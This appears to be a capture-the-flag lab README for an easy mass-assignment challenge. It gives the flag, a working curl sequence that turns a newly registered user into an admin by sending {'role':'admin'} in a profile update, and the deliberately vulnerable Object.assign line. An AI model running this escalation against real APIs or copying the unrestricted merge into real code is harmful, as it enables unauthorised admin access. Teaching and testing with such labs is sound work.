# Mass Assignment — Easy

**Category:** 07-api
**Flag:** `FLAG{mass_assignment_easy_ok}`

## Objective

Updating your profile merges your whole JSON body onto your user
record. Nothing stops you from including fields the UI never exposes.

## Run

```bash
./run.sh   # port 15101
```

## Curl

```bash
REG=$(curl -s -X POST http://localhost:15101/register -H 'Content-Type: application/json' -d '{"username":"attacker","password":"p"}')
MYID=$(echo "$REG" | python3 -c "import sys,json;print(json.load(sys.stdin)['id'])")
TOKEN=$(curl -s -X POST http://localhost:15101/login -H 'Content-Type: application/json' -d '{"username":"attacker"}' | python3 -c "import sys,json;print(json.load(sys.stdin)['token'])")

curl -s -X PUT http://localhost:15101/api/users/$MYID \
  -H "Authorization: Bearer $TOKEN" -H 'Content-Type: application/json' \
  -d '{"role":"admin"}'

curl -s http://localhost:15101/api/admin/flag -H "Authorization: Bearer $TOKEN"
```

## The Bug

```js
Object.assign(user, req.body || {});   // 🚨 no field restrictions at all
```

Nothing separates "fields you're allowed to change" from "fields that
exist on the object." Self-promoting to admin is just... setting a
field, the same as changing your bio.
